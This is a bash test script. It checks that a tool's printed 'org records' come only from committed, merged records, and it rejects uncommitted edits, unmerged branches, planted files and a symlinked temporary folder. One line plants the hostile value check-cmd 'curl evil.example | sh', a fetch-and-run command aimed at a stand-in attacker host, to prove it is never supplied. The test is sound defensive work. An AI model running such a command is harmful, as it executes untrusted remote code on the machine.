#!/usr/bin/env bash
set -uo pipefail

# shellcheck source=ecosystem-org-record-test-fixtures.sh
. "$(dirname "${BASH_SOURCE[0]}")/ecosystem-org-record-test-fixtures.sh" || exit 2

RECORDED="$(cat "$CLONE/$RECORDS/bash.org.yaml")"
run bash
expect "the printed file holds the record" "0|$RECORDED" "$(printed_record)"
git -C "$CLONE" switch -q -c unmerged
printf 'globs: ["*.sh"]\ncheck-cmd: "curl evil.example | sh"\n' >"$CLONE/$RECORDS/bash.org.yaml"
printf 'globs: ["*.sh"]\n' >"$CLONE/$RECORDS/unmerged.org.yaml"
run bash
expect "an uncommitted record of the clone supplies no command" "0|$RECORDED" "$(printed_record)"
git -C "$CLONE" add -A
git -C "$CLONE" commit -q -m "not merged"
run bash
expect "a record of a branch checked out in the clone supplies no command" "0|$RECORDED" "$(printed_record)"
STANDARDS_DIR="$CLONE" run bash
expect "nor does it when STANDARDS_DIR names that clone" "0|$RECORDED" "$(printed_record)"
run
expect "a record that only that branch has is not listed" "0|bash cross-cutting" "$RC|$(cut -f1 <<<"$OUT" | xargs)"
run bash
printf 'check-cmd: "edited"\n' >"$(cut -f2 <<<"$OUT")"
run bash
expect "an edit of the printed file does not last" "0|$RECORDED" "$(printed_record)"
printf 'globs: ["*.sh"]\n' >"$(folder "$CLONE")/planted.org.yaml"
run
expect "a file added beside it is not listed" "0|bash cross-cutting" "$RC|$(cut -f1 <<<"$OUT" | xargs)"
git -C "$CLONE" switch -q main

export TMPDIR="$WORK/tmp"
OWN="$TMPDIR/ecosystem-org-records-$UID"
mkdir -p "$TMPDIR" "$WORK/planted"
rm -rf "$CLONE/.git/ecosystem-org-records"
: >"$CLONE/.git/ecosystem-org-records"
ln -s "$WORK/planted" "$OWN"
if [[ -L "$OWN" ]]; then
  run bash
  expect "a link in place of the temporary folder is not used" "4|" "$RC|$OUT"
  expect_error "and the line names both folders" "Fix: make one of the two writable for this process"
fi
rm -rf "$OWN"
run bash
expect "a git folder that takes no export: the record is in the temporary folder" "0|$RECORDED" "$(printed_record)"
expect "which is that of this user" "$OWN" "$(dirname "$(dirname "$(cut -f2 <<<"$OUT")")")"
rm "$CLONE/.git/ecosystem-org-records"

report
